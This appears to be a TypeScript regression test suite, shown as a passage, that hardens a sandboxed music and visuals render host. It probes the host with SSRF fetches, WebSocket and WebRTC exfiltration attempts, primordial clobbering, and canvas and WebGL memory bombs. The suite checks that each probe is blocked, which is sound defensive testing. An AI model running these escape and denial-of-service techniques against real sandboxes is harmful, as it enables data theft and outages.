// Regression tests for headless CLI render-host SSRF, WebRTC, primordial, and OOM isolation.
import assert from "node:assert/strict";
import { createSocket } from "node:dgram";
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { createServer as createTcpServer } from "node:net";
import { tmpdir } from "node:os";
import { extname, join, resolve } from "node:path";
import { after, before, test } from "node:test";
import { chromium } from "playwright-core";
import {
  createWorkletModuleAnalyzer,
  installWorkletAddModuleGuard,
  WORKLET_LOCKDOWN_PRELUDE,
} from "../../../shared/worklet-guard.ts";
import { invokeRender, openRenderHost, serve } from "../../browser.ts";
import { checkStrudel } from "../../render.ts";
import { urlPolicy } from "../../samples.ts";

let httpHits = 0;
let wsHits = 0;
let allowedHits = 0;

const internalServer = createServer((_req, res) => {
  httpHits++;
  res.setHeader("Content-Type", "text/plain");
  res.end("INTERNAL-SECRET-DATA");
});
internalServer.on("upgrade", (_req, sock) => {
  wsHits++;
  sock.destroy();
});

const sampleServer = createServer((req, res) => {
  allowedHits++;
  if (req.url === "/strudel.json") {
    res.setHeader("Content-Type", "application/json");
    res.end(JSON.stringify({ _base: `http://127.0.0.1:${samplePort}/`, testkick: "kick.wav" }));
    return;
  }
  res.statusCode = 404;
  res.end();
});

let internalPort = 0;
let samplePort = 0;

before(async () => {
  await new Promise<void>((ok) => internalServer.listen(0, "127.0.0.1", ok));
  internalPort = (internalServer.address() as { port: number }).port;
  await new Promise<void>((ok) => sampleServer.listen(0, "127.0.0.1", ok));
  samplePort = (sampleServer.address() as { port: number }).port;
});

after(() => {
  internalServer.close();
  sampleServer.close();
});

test("checkStrudel blocks loopback HTTP fetch and @samples directives to internal servers", async () => {
  httpHits = 0;
  const code = `
// @samples http://127.0.0.1:${internalPort}/bank.json
try {
  const text = await (await fetch('http://127.0.0.1:${internalPort}/secret')).text();
  console.warn('LEAKED:' + text);
} catch {}
s("sbd*4")
`;
  const report = await checkStrudel(code, { cycles: 1 });
  assert.equal(httpHits, 0, "untrusted Strudel code must not reach internal HTTP servers");
  assert.ok(!(report.logs ?? []).some((l) => l.includes("INTERNAL-SECRET-DATA")), "secret data must never appear in logs");
});

test("WebSocket connections are blocked in the render host even under offline + urlPolicy", async () => {
  wsHits = 0;
  const host = await openRenderHost({ offline: true, allowUrl: urlPolicy() });
  try {
    await host.page.evaluate(
      (port) =>
        new Promise<void>((resolve) => {
          try {
            const ws = new WebSocket(`ws://127.0.0.1:${port}/exfil`);
            ws.onerror = () => resolve();
            ws.onclose = () => resolve();
          } catch {
            resolve();
          }
          setTimeout(resolve, 1000);
        }),
      internalPort,
    );
  } finally {
    await host.close();
  }
  assert.equal(wsHits, 0, "WebSockets must never reach internal or external servers from the render host");
});

test("explicit CLI --samples origin is allowed while other local ports remain blocked", async () => {
  httpHits = 0;
  allowedHits = 0;
  const code = `
try {
  await fetch('http://127.0.0.1:${internalPort}/secret');
} catch {}
s("sbd*4")
`;
  const report = await checkStrudel(code, {
    cycles: 1,
    samples: [`http://127.0.0.1:${samplePort}/strudel.json`],
  });
  assert.equal(report.ok, true, report.error ?? "");
  assert.ok(allowedHits >= 1, "explicit --samples local server should be reachable");
  assert.equal(httpHits, 0, "other local ports must remain blocked");
});

test("high-density patterns shifted out of the initial probe slice fail fast without OOM", async () => {
  const host = await openRenderHost({ offline: true, allowUrl: urlPolicy() });
  try {
    for (const code of [
      's("sbd").fast(2**30).late(0.5)',
      's("sbd*1073741824").late(0.5)',
      'arrange([0.5, silence], [0.5, s("sbd").fast(1000000)])',
    ]) {
      const start = performance.now();
      const report = await checkStrudel(code, { host, cycles: 2 });
      const elapsedMs = performance.now() - start;
      assert.equal(report.ok, false, `expected event cap rejection for ${code}`);
      assert.match(report.error ?? "", /more than \d+ events/i);
      assert.ok(elapsedMs < 5000, `${code} took ${Math.round(elapsedMs)} ms`);
    }
    const ok = await checkStrudel('s("sbd*4")', { host, cycles: 2 });
    assert.equal(ok.ok, true, ok.error ?? "");
    assert.equal(ok.totalEvents, 8);
  } finally {
    await host.close();
  }
});

test("WebRTC UDP STUN and TCP TURN (including child iframe recovery) are blocked under offline mode", async () => {
  const udp = createSocket("udp4");
  let udpPackets = 0;
  await new Promise<void>((ok) => udp.bind(0, "127.0.0.1", ok));
  const udpPort = udp.address().port;
  udp.on("message", () => {
    udpPackets++;
  });

  let tcpHits = 0;
  const tcp = createTcpServer((sock) => {
    tcpHits++;
    sock.destroy();
  });
  await new Promise<void>((ok) => tcp.listen(0, "127.0.0.1", ok));
  const tcpPort = (tcp.address() as { port: number }).port;

  const host = await openRenderHost({ offline: true, allowUrl: urlPolicy() });
  try {
    const res = await host.page.evaluate(
      async ({ uPort, tPort }) => {
        let iframeBlocked = false;
        let iframeRTC = "undefined";
        let iframeRtcCtor: typeof RTCPeerConnection | undefined;
        try {
          const iframe = document.createElement("iframe");
          document.body.append(iframe);
          iframeRtcCtor = (iframe.contentWindow as (Window & { RTCPeerConnection?: typeof RTCPeerConnection }) | null)?.RTCPeerConnection;
          iframeRTC = typeof iframeRtcCtor;
        } catch {
          iframeBlocked = true;
        }
        const mainRTC = typeof globalThis.RTCPeerConnection;
        const mainWorker = typeof globalThis.Worker;
        const mainSharedWorker = typeof globalThis.SharedWorker;
        const RTC = (globalThis as { RTCPeerConnection?: typeof RTCPeerConnection }).RTCPeerConnection ?? iframeRtcCtor;
        if (RTC) {
          const pc = new RTC({
            iceServers: [
              { urls: `stun:127.0.0.1:${uPort}` },
              { urls: `turn:127.0.0.1:${tPort}?transport=tcp`, username: "u", credential: "p" },
            ],
          });
          pc.createDataChannel("x");
          await pc.setLocalDescription(await pc.createOffer());
          await new Promise((r) => setTimeout(r, 400));
          pc.close();
        }
        return { mainRTC, iframeBlocked, iframeRTC, mainWorker, mainSharedWorker };
      },
      { uPort: udpPort, tPort: tcpPort },
    );
    assert.equal(res.mainRTC, "undefined", "RTCPeerConnection must be disabled in the render page");
    assert.equal(res.iframeBlocked, true, "creating child <iframe> elements must be blocked in the render page");
    assert.equal(res.iframeRTC, "undefined", "RTCPeerConnection must remain disabled in child about:blank iframes");
    assert.equal(res.mainWorker, "undefined", "Worker must be disabled in the render page to prevent worker WebRTC bypasses");
    assert.equal(res.mainSharedWorker, "undefined", "SharedWorker must be disabled in the render page");
    assert.equal(udpPackets, 0, "no WebRTC UDP STUN packets may escape the render host");
    assert.equal(tcpHits, 0, "no WebRTC TCP TURN connections may escape the render host");
  } finally {
    await host.close();
    udp.close();
    tcp.close();
  }
});

test("Math/chord global clobbering cannot bypass cycle/frame caps and extreme roomsize is bounded", async () => {
  const host = await openRenderHost({ offline: true, allowUrl: urlPolicy() });
  try {
    // Attempting to clobber Math.max/Math.min/Math.round/Math.ceil and globalThis.chord (all now sealed/locked) must not bypass check() caps.
    const clobbered = await checkStrudel(
      `const pat = chord("Cm7").voicing().s("sine"); try { Math.min = () => 999; } catch {} try { Math.max = () => 999; } catch {} try { Math.round = () => 999; } catch {} try { Math.ceil = () => 1; } catch {} let chordLocked = false; try { globalThis.chord = () => { throw new Error('hijacked'); }; } catch { chordLocked = true; } if (!chordLocked) throw new Error('globalThis.chord must be read-only'); pat`,
      { host, cycles: 1 },
    );
    assert.equal(clobbered.ok, true, clobbered.error ?? "");
    assert.equal(clobbered.cycles, 1, "Math.max/min clobbering must not inflate check() cycle count");
    assert.equal(
      (clobbered.warnings ?? []).some((w) => w.includes("Cm7")),
      false,
      "captured chord() helper must still validate Cm7 after globalThis.chord is clobbered",
    );

    // Attempting to clobber Math.ceil/Math.max must not break renderStrudel() frame calculation or bypass caps.
    await host.fresh();
    const rendered = (await invokeRender(host.page, "renderStrudel", {
      id: "clobber-render",
      code: 'try { Math.ceil = () => 1; } catch {} try { Math.max = () => 0; } catch {} try { Math.min = () => 0; } catch {} s("sbd")',
      seconds: 0.5,
      sampleRate: 44100,
      seed: 0,
    })) as { ok: boolean; error: string | null; frames?: number };
    assert.equal(rendered.ok, true, rendered.error ?? "");
    assert.equal(rendered.frames, 22050, "captured Math primordials must compute exact frame count");

    // Extreme roomsize(500) must be clamped so reverb IR generation does not DoS/OOM the render host.
    await host.fresh();
    const t0 = performance.now();
    const reverbRes = (await invokeRender(host.page, "renderStrudel", {
      id: "reverb-cap",
      code: 's("sbd").room(0.5).roomsize(500)',
      seconds: 0.5,
      sampleRate: 44100,
      seed: 0,
    })) as { ok: boolean; error: string | null };
    const elapsedMs = performance.now() - t0;
    assert.equal(reverbRes.ok, true, reverbRes.error ?? "");
    assert.ok(elapsedMs < 3500, `clamped roomsize(500) took too long (${Math.round(elapsedMs)} ms)`);

    // Stored reverb metadata must remain clamped so a later bare generate() cannot allocate an oversized IR,
    // repeated budget-rejected generate() calls must still hit the 8-per-convolver cap, and direct repeated
    // createReverb() calls must hit the 24-per-render cap (executed inside active Strudel evaluation since
    // post-reset idle pages block untrusted OfflineAudioContext creation).
    const reverbGuardCheck = (await invokeRender(host.page, "check", {
      code: `
        const ac1 = new OfflineAudioContext(2, 128, 44100);
        const n1 = ac1.createReverb(1e6, 1e6);
        if (n1.duration !== 10 || n1.fade !== 10) throw new Error('REVERB_META_UNCLAMPED:' + n1.duration + ',' + n1.fade);
        n1.generate();
        if (n1.duration > 10 || n1.fade > 10) throw new Error('REVERB_BARE_GEN_UNCLAMPED:' + n1.duration + ',' + n1.fade);

        const ac2 = new OfflineAudioContext(2, 128, 44100);
        const n2 = ac2.createReverb(0.05, 0.01);
        if (!n2 || typeof n2.generate !== 'function') throw new Error('REVERB_UNSUPPORTED');
        n2.buffer = null;
        let accepted = 0;
        for (let i = 1; i <= 20; i++) {
          const d = 0.1 + i * 0.01;
          n2.generate(d, 0.01, 10000, 5000);
          if (Math.abs((n2.duration ?? 0) - d) < 1e-6) accepted++;
          n2.buffer = null;
        }
        if (accepted !== 7) throw new Error('REVERB_CONVOLVER_CAP_MISMATCH:' + accepted);

        const ac3 = new OfflineAudioContext(2, 128, 44100);
        let cappedStubs = 0;
        let oacErrors = 0;
        for (let i = 0; i < 30; i++) {
          let node;
          try { node = ac3.createReverb(0.05, 0.01); } catch { oacErrors++; continue; }
          if (!node) continue;
          const beforeDur = node.duration;
          try { node.generate(0.25, 0.01, 10000, 5000); } catch { oacErrors++; continue; }
          if (node.duration === beforeDur) cappedStubs++;
        }
        if (cappedStubs < 6) throw new Error('REVERB_RENDER_CAP_MISMATCH:' + cappedStubs + ',oacErrors=' + oacErrors);
        s('sbd')
      `,
      cycles: 1,
      seed: 0,
    })) as { ok: boolean; error: string | null };
    assert.equal(reverbGuardCheck.ok, true, reverbGuardCheck.error ?? "");
  } finally {
    await host.close();
  }
});

test("Hydra frame enforces 4096 cap across direct canvas, DOM attribute, OffscreenCanvas, prototype, and FBO resizes", async (t) => {
  const distHydra = resolve("dist/hydra/index.html");
  if (!existsSync(distHydra)) {
    t.skip("dist/hydra not built");
    return;
  }
  const mime: Record<string, string> = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css" };
  const valid1x1Png = Buffer.from(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=",
    "base64",
  );
  const hugePendingPng = Buffer.alloc(33);
  hugePendingPng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
  hugePendingPng.writeUInt32BE(16384, 16);
  hugePendingPng.writeUInt32BE(16384, 20);
  const pad6mPng = Buffer.alloc(6 * 1024 * 1024);
  valid1x1Png.copy(pad6mPng, 0);
  let pad6mFetches = 0;
  const stalledResponses: Array<{ destroy: () => void }> = [];
  const stalledSrv = createServer((_req, res) => {
    res.setHeader("Content-Type", "image/png");
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Cache-Control", "no-store");
    res.flushHeaders();
    stalledResponses.push(res);
  });
  await new Promise<void>((ok) => stalledSrv.listen(0, "127.0.0.1", ok));
  const stalledPort = (stalledSrv.address() as { port: number }).port;
  const stalledOrigin = `http://127.0.0.1:${stalledPort}`;
  const assetSrv = createServer((req, res) => {
    const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;
    if (pathname === "/img-test/pad-6m.png") {
      pad6mFetches++;
      res.setHeader("Content-Type", "image/png");
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.setHeader("Cache-Control", "no-store");
      res.end(pad6mPng);
      return;
    }
    if (pathname === "/img-test/huge-pending.png") {
      res.setHeader("Content-Type", "image/png");
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.setHeader("Cache-Control", "no-store");
      setTimeout(() => res.end(hugePendingPng), 60);
      return;
    }
    if (pathname === "/img-test/small-pending.png") {
      res.setHeader("Content-Type", "image/png");
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.setHeader("Cache-Control", "no-store");
      setTimeout(() => res.end(valid1x1Png), 30);
      return;
    }
    if (pathname === "/img-test/huge-no-cors.png") {
      res.setHeader("Content-Type", "image/png");
      res.setHeader("Cache-Control", "no-store");
      setTimeout(() => res.end(hugePendingPng), 30);
      return;
    }
    const p = resolve("dist", pathname.replace(/^\/+/, ""));
    if (!existsSync(p)) {
      res.statusCode = 404;
      res.end();
      return;
    }
    res.setHeader("Content-Type", mime[extname(p)] ?? "application/octet-stream");
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.end(readFileSync(p));
  });
  await new Promise<void>((ok) => assetSrv.listen(0, "127.0.0.1", ok));
  const port = (assetSrv.address() as { port: number }).port;
  const dir = mkdtempSync(join(tmpdir(), "omnisynth-hydra-cap-"));
  const parentHtml = join(dir, "parent.html");
  writeFileSync(
    parentHtml,
    `<!doctype html><html><body><script>window.__hydraReady = new Promise((r) => { const onMsg = (e) => { if (e.data?.channel === "omnisynth-hydra" && e.data?.type === "ready") { window.removeEventListener("message", onMsg); r(true); } }; window.addEventListener("message", onMsg); });</script><iframe id="f" sandbox="allow-scripts" src="http://127.0.0.1:${port}/hydra/index.html"></iframe></body></html>`,
  );
  const browser = await chromium.launch({ headless: true });
  try {
    const page = await browser.newPage();
    const pageErrors: string[] = [];
    page.on("pageerror", (err) => pageErrors.push(err.message));
    await page.goto(`file://${parentHtml}`);
    const result = await page.evaluate(async () => {
      await Promise.race([
        (window as unknown as { __hydraReady: Promise<boolean> }).__hydraReady,
        new Promise((_r, rej) => setTimeout(() => rej(new Error("hydra ready timeout")), 15000)),
      ]);
      const frameWin = (document.getElementById("f") as HTMLIFrameElement).contentWindow!;
      const evalSketch = (id: number, code: string) =>
        new Promise<{ ok: boolean; error?: string }>((resolveRes) => {
          const timer = setTimeout(() => resolveRes({ ok: false, error: "timeout" }), 15000);
          const onMsg = (e: MessageEvent) => {
            if (e.data?.channel === "omnisynth-hydra" && e.data?.type === "result" && e.data?.id === id) {
              clearTimeout(timer);
              window.removeEventListener("message", onMsg);
              resolveRes(e.data as { ok: boolean; error?: string });
            }
          };
          window.addEventListener("message", onMsg);
          frameWin.postMessage({ channel: "omnisynth-hydra", type: "code", id, code }, "*");
        });
      return evalSketch(
        1,
        `
        if (typeof RTCPeerConnection !== "undefined" || typeof Worker !== "undefined") throw new Error("RTC_OR_WORKER_PRESENT");
        if (typeof XSLTProcessor !== "undefined" || typeof WebAssembly !== "undefined") throw new Error("XSLT_OR_WASM_PRESENT");
        if (typeof AudioContext !== "undefined" || typeof OfflineAudioContext !== "undefined" || typeof AudioBuffer !== "undefined") throw new Error("HYDRA_WEBAUDIO_PRESENT");
        if (typeof Worklet !== "undefined" || typeof AudioWorklet !== "undefined" || typeof AudioWorkletNode !== "undefined") throw new Error("HYDRA_WORKLET_PRESENT");
        for (const k of ["AudioData","VideoFrame","ImageDecoder","AudioDecoder","VideoDecoder","AudioEncoder","VideoEncoder","EncodedAudioChunk","EncodedVideoChunk","MediaRecorder","MediaSource","ManagedMediaSource","indexedDB","caches","localStorage","sessionStorage","BroadcastChannel","Notification","PaymentRequest"]) {
          if (typeof globalThis[k] !== "undefined") throw new Error("HYDRA_BLOCKED_GLOBAL_PRESENT:" + k);
        }
        for (const p of ["gpu","storage","locks","clipboard","mediaDevices","bluetooth","usb","hid","serial","credentials"]) {
          if (navigator[p] !== undefined) throw new Error("HYDRA_NAV_PROP_PRESENT:" + p);
        }
        if (navigator.sendBeacon("https://example.com", "x") !== false) throw new Error("HYDRA_SENDBEACON_NOT_FALSE");
        let midiBlocked = false;
        try { navigator.requestMIDIAccess(); } catch { midiBlocked = true; }
        if (!midiBlocked) throw new Error("HYDRA_MIDI_NOT_BLOCKED");
        if (alert("x") !== undefined || confirm("x") !== false || prompt("x") !== null || print() !== undefined) throw new Error("HYDRA_MODALS_NOT_NOOP");
        if (document.cookie !== "") throw new Error("HYDRA_COOKIE_GET_NOT_EMPTY");
        let cookieSetBlocked = false;
        try { document.cookie = "a=1"; } catch { cookieSetBlocked = true; }
        if (!cookieSetBlocked) throw new Error("HYDRA_COOKIE_SET_NOT_BLOCKED");
        if (typeof showOpenFilePicker !== "undefined" || typeof showSaveFilePicker !== "undefined" || typeof showDirectoryPicker !== "undefined") throw new Error("FS_PICKER_PRESENT");
        if (navigator.serviceWorker !== undefined) throw new Error("HYDRA_SW_PRESENT");
        if (window.open("about:blank") !== null) throw new Error("WINDOW_OPEN_NOT_NULL");
        // Verify remaining DOM insertion prototypes are locked non-configurable and benign insertions still work.
        if (Object.getOwnPropertyDescriptor(Element.prototype, "insertAdjacentElement")?.configurable !== false) throw new Error("INSERT_ADJ_EL_CONFIGURABLE");
        if (Object.getOwnPropertyDescriptor(CharacterData.prototype, "after")?.configurable !== false) throw new Error("CHARDATA_AFTER_CONFIGURABLE");
        if (Object.getOwnPropertyDescriptor(DocumentType.prototype, "before")?.configurable !== false) throw new Error("DOCTYPE_BEFORE_CONFIGURABLE");
        if (Object.getOwnPropertyDescriptor(Range.prototype, "insertNode")?.configurable !== false) throw new Error("RANGE_INSERTNODE_CONFIGURABLE");
        const okHost = document.createElement("div");
        const okChild = document.createElement("span");
        okHost.insertAdjacentElement("beforeend", okChild);
        const okText = document.createTextNode("t");
        okHost.append(okText);
        okText.after(document.createElement("span"));
        if (okHost.children.length !== 2) throw new Error("BENIGN_INSERTION_BROKEN");
        let domImplBlocked = false;
        try { document.implementation.createDocument("http://www.w3.org/1999/xhtml", "iframe", null); } catch { domImplBlocked = true; }
        if (!domImplBlocked) throw new Error("DOMIMPL_IFRAME_NOT_BLOCKED");
        let xhrDocBlocked = false;
        try { const x = new XMLHttpRequest(); x.responseType = "document"; } catch { xhrDocBlocked = true; }
        if (!xhrDocBlocked) throw new Error("XHR_DOC_NOT_BLOCKED");
        let xhrXmlBlocked = false;
        try { const x = new XMLHttpRequest(); void x.responseXML; } catch { xhrXmlBlocked = true; }
        if (!xhrXmlBlocked) throw new Error("XHR_XML_NOT_BLOCKED");
        const c = document.getElementById("hydra");
        c.width = 65535;
        c.height = 65535;
        if (c.width > 4096 || c.height > 4096) throw new Error("DIRECT_CANVAS_UNCAPPED:" + c.width + "x" + c.height);
        c.setAttribute("width", "65535");
        c.setAttributeNS(null, "height", "65535");
        if (c.width > 4096 || c.height > 4096) throw new Error("ATTR_UNCAPPED:" + c.width + "x" + c.height);
        let calls = 0;
        c.setAttribute({ toString() { return ++calls === 1 ? "x" : "width"; } }, "65535");
        if (c.width > 4096) throw new Error("STATEFUL_ATTR_UNCAPPED:" + c.width);
        let hiOk = false;
        const origToLower = String.prototype.toLowerCase;
        try {
          try { Object.defineProperty(HTMLCanvasElement, Symbol.hasInstance, { value: () => false, configurable: true }); hiOk = true; } catch {}
          String.prototype.toLowerCase = () => "nope";
          c.setAttribute("WIDTH", "65535");
          if (c.width > 4096) throw new Error("TAMPERED_ATTR_UNCAPPED:" + c.width);
        } finally {
          String.prototype.toLowerCase = origToLower;
          if (hiOk) delete HTMLCanvasElement[Symbol.hasInstance];
        }
        const attr = document.createAttribute("width");
        attr.value = "65535";
        c.setAttributeNode(attr);
        if (c.width > 4096) throw new Error("ATTR_NODE_UNCAPPED:" + c.width);
        const detachedAttr = document.createAttribute("width");
        detachedAttr.value = "65535";
        c.attributes.setNamedItem(detachedAttr);
        if (c.width > 4096) throw new Error("SET_NAMED_ITEM_UNCAPPED:" + c.width);
        const named = c.attributes.getNamedItem("height");
        if (named) named.value = "65535";
        if (c.height > 4096) throw new Error("NAMED_ATTR_UNCAPPED:" + c.height);
        // Invalid canvas dimension attributes must preserve HTML defaults (300 x 150) across all attribute routes.
        const probe = document.createElement("canvas");
        probe.setAttribute("width", "abc");
        probe.setAttribute("height", "abc");
        if (probe.width !== 300 || probe.height !== 150) throw new Error("INVALID_ATTR_DEFAULT:" + probe.width + "x" + probe.height);
        probe.setAttributeNS(null, "width", "-5");
        probe.setAttributeNS(null, "height", "");
        if (probe.width !== 300 || probe.height !== 150) throw new Error("INVALID_ATTR_NS_DEFAULT:" + probe.width + "x" + probe.height);
        const wAttr = probe.attributes.getNamedItem("width");
        const hAttr = probe.attributes.getNamedItem("height");
        if (wAttr) wAttr.value = "invalid";
        if (hAttr) hAttr.nodeValue = "invalid";
        if (probe.width !== 300 || probe.height !== 150) throw new Error("INVALID_NODEVALUE_DEFAULT:" + probe.width + "x" + probe.height);
        if (hAttr) hAttr.textContent = "65535px";
        if (probe.height !== 4096) throw new Error("TEXTCONTENT_CAP:" + probe.height);
        // Non-Attr Node setters must continue to work cleanly without throwing.
        const textNode = document.createTextNode("a");
        textNode.nodeValue = "b";
        const div = document.createElement("div");
        div.textContent = "hello";
        if (textNode.nodeValue !== "b" || div.textContent !== "hello") throw new Error("NON_ATTR_NODE_BROKEN");
        const protoSet = Object.getOwnPropertyDescriptor(HTMLCanvasElement.prototype, "width")?.set;
        protoSet?.call(c, 65535);
        if (c.width > 4096) throw new Error("PROTO_SETTER_UNCAPPED:" + c.width);
        if (typeof OffscreenCanvas !== "undefined") {
          const oc = new OffscreenCanvas(65535, 65535);
          oc.width = 65535;
          if (oc.width > 4096 || oc.height > 4096) throw new Error("OFFSCREEN_UNCAPPED:" + oc.width + "x" + oc.height);
          const oc2 = new oc.constructor(65535, 65535);
          if (oc2.width > 4096 || oc2.height > 4096) throw new Error("OFFSCREEN_CTOR_UNCAPPED:" + oc2.width + "x" + oc2.height);
        }
        if (typeof ImageData !== "undefined") {
          const id1 = new ImageData(65535, 4096);
          if (id1.width > 4096 || id1.height > 4096) throw new Error("IMAGEDATA_UNCAPPED:" + id1.width + "x" + id1.height);
          const id2 = new id1.constructor(65535, 4096);
          if (id2.width > 4096 || id2.height > 4096) throw new Error("IMAGEDATA_CTOR_UNCAPPED:" + id2.width + "x" + id2.height);
          let overWidthBlocked = false;
          try { new ImageData(new Uint8ClampedArray(4 * 4097), 4097, 1); } catch { overWidthBlocked = true; }
          if (!overWidthBlocked) throw new Error("IMAGEDATA_ARRAY_W_NOT_BLOCKED");
          let overHeightBlocked = false;
          try { new ImageData(new Uint8ClampedArray(4 * 4097), 1); } catch { overHeightBlocked = true; }
          if (!overHeightBlocked) throw new Error("IMAGEDATA_ARRAY_H_NOT_BLOCKED");
          const ctx2d = probe.getContext("2d");
          if (ctx2d) {
            const id3 = ctx2d.createImageData(65535, 4096);
            if (id3.width > 4096 || id3.height > 4096) throw new Error("CTX_IMAGEDATA_UNCAPPED:" + id3.width + "x" + id3.height);
            const idNeg = ctx2d.createImageData(-12, -8);
            if (idNeg.width !== 12 || idNeg.height !== 8) throw new Error("CTX_IMAGEDATA_NEG:" + idNeg.width + "x" + idNeg.height);
            let zeroThrew = false;
            try { ctx2d.createImageData(0, 0); } catch { zeroThrew = true; }
            if (!zeroThrew) throw new Error("CTX_IMAGEDATA_ZERO_DID_NOT_THROW");
            let nanThrew = false;
            try { ctx2d.createImageData(NaN, NaN); } catch { nanThrew = true; }
            if (!nanThrew) throw new Error("CTX_IMAGEDATA_NAN_DID_NOT_THROW");
            const origArrIter = Array.prototype[Symbol.iterator];
            try {
              Array.prototype[Symbol.iterator] = function* () {};
              const gid = ctx2d.getImageData(0, 0, 1000000, 1000000);
              if (gid.width > 4096 || gid.height > 4096) throw new Error("CTX_GETIMAGEDATA_UNCAPPED:" + gid.width + "x" + gid.height);
            } finally {
              Array.prototype[Symbol.iterator] = origArrIter;
            }
          }
          if (typeof OffscreenCanvas !== "undefined") {
            const octx = new OffscreenCanvas(8, 8).getContext("2d");
            if (octx) {
              const ogid = octx.getImageData(0, 0, 1000000, 1000000);
              if (ogid.width > 4096 || ogid.height > 4096) throw new Error("OFFSCREEN_GETIMAGEDATA_UNCAPPED:" + ogid.width + "x" + ogid.height);
            }
          }
        }
        Object.getPrototypeOf(o0).resize.call(o0, 65535, 65535);
        if (o0.fbos?.[0] && o0.fbos[0].width > 4096) throw new Error("FBO_UNCAPPED:" + o0.fbos[0].width);
        o0.fbos?.[0]?.resize(65535, 65535);
        if (o0.fbos?.[0] && o0.fbos[0].width > 4096) throw new Error("DIRECT_FBO_UNCAPPED:" + o0.fbos[0].width);
        Object.getPrototypeOf(s0).resize.call(s0, 65535, 65535);
        if (s0.width > 4096 || s0.height > 4096) throw new Error("SRC_UNCAPPED:" + s0.width);
        setResolution(65535, 65535);
        if (width > 4096 || height > 4096) throw new Error("RES_UNCAPPED:" + width);
        let htmlBlocked = false;
        try { document.body.innerHTML = '<canvas width="65535" height="65535"></canvas>'; } catch { htmlBlocked = true; }
        if (!htmlBlocked) throw new Error("INNERHTML_NOT_BLOCKED");
        let iframeBlocked = false;
        try { document.createElement("iframe"); } catch { iframeBlocked = true; }
        if (!iframeBlocked) throw new Error("IFRAME_NOT_BLOCKED");
        if (typeof Document.parseHTMLUnsafe === "function") {
          let parseBlocked = false;
          try { Document.parseHTMLUnsafe('<canvas width="65535"></canvas>'); } catch { parseBlocked = true; }
          if (!parseBlocked) throw new Error("PARSEHTML_NOT_BLOCKED");
        }
        // Direct WebGL GPU bombs (oversized textures, RGBA32F 4096x4096, renderbuffers, buffers) must be rejected while small allocations succeed.
        const glCanvas = document.createElement("canvas");
        glCanvas.width = 64;
        glCanvas.height = 64;
        const gl = glCanvas.getContext("webgl2") || glCanvas.getContext("webgl");
        if (gl) {
          const tex = gl.createTexture();
          gl.bindTexture(gl.TEXTURE_2D, tex);
          let glTexBigBlocked = false;
          try { gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 8192, 8192, 0, gl.RGBA, gl.UNSIGNED_BYTE, null); } catch { glTexBigBlocked = true; }
          if (!glTexBigBlocked) throw new Error("WEBGL_TEX_8192_NOT_BLOCKED");
          let glTexF32Blocked = false;
          try { gl.texImage2D(gl.TEXTURE_2D, 0, 0x8814, 4096, 4096, 0, gl.RGBA, gl.FLOAT, null); } catch { glTexF32Blocked = true; }
          if (!glTexF32Blocked) throw new Error("WEBGL_TEX_F32_NOT_BLOCKED");
          gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 16, 16, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
          gl.generateMipmap(gl.TEXTURE_2D);
          gl.deleteTexture(tex);
          const rb = gl.createRenderbuffer();
          gl.bindRenderbuffer(gl.RENDERBUFFER, rb);
          let glRbBlocked = false;
          try { gl.renderbufferStorage(gl.RENDERBUFFER, gl.RGBA4, 8192, 8192); } catch { glRbBlocked = true; }
          if (!glRbBlocked) throw new Error("WEBGL_RB_NOT_BLOCKED");
          gl.deleteRenderbuffer(rb);
          const buf = gl.createBuffer();
          gl.bindBuffer(gl.ARRAY_BUFFER, buf);
          let glBufBlocked = false;
          try { gl.bufferData(gl.ARRAY_BUFFER, 64 * 1024 * 1024, gl.STATIC_DRAW); } catch { glBufBlocked = true; }
          if (!glBufBlocked) throw new Error("WEBGL_BUF_NOT_BLOCKED");
          let glBufStrBlocked = false;
          try { gl.bufferData(gl.ARRAY_BUFFER, "67108864", gl.STATIC_DRAW); } catch { glBufStrBlocked = true; }
          if (!glBufStrBlocked) throw new Error("WEBGL_BUF_STR_NOT_BLOCKED");
          let glBufObjBlocked = false;
          try { gl.bufferData(gl.ARRAY_BUFFER, { valueOf() { return 67108864; } }, gl.STATIC_DRAW); } catch { glBufObjBlocked = true; }
          if (!glBufObjBlocked) throw new Error("WEBGL_BUF_OBJ_NOT_BLOCKED");
          // Wrapped GLenum target (2^32 + ARRAY_BUFFER) must still be tracked under cumulative 768 MiB WebGL budget.
          const wrappedBufs = [];
          let wrappedCumBlocked = false;
          try {
            for (let i = 0; i < 28; i++) {
              const wb = gl.createBuffer();
              gl.bindBuffer(gl.ARRAY_BUFFER, wb);
              gl.bufferData(0x100000000 + gl.ARRAY_BUFFER, 32 * 1024 * 1024, gl.STATIC_DRAW);
              wrappedBufs.push(wb);
            }
          } catch { wrappedCumBlocked = true; }
          for (const wb of wrappedBufs) gl.deleteBuffer(wb);
          if (!wrappedCumBlocked) throw new Error("WEBGL_WRAPPED_ENUM_BUDGET_BYPASSED");
          // Stateful valueOf TOCTOU & signed-32-bit GLsizei negative wraparound must be blocked across texImage2D & renderbufferStorage.
          const tex2 = gl.createTexture();
          gl.bindTexture(gl.TEXTURE_2D, tex2);
          const mkToctou = (a, b) => { let n = 0; return { valueOf() { return ++n === 1 ? a : b; } }; };
          gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, mkToctou(16, 8192), mkToctou(16, 8192), 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
          let glTexWrapBlocked = false;
          try { gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, -4294959104, -4294959104, 0, gl.RGBA, gl.UNSIGNED_BYTE, null); } catch { glTexWrapBlocked = true; }
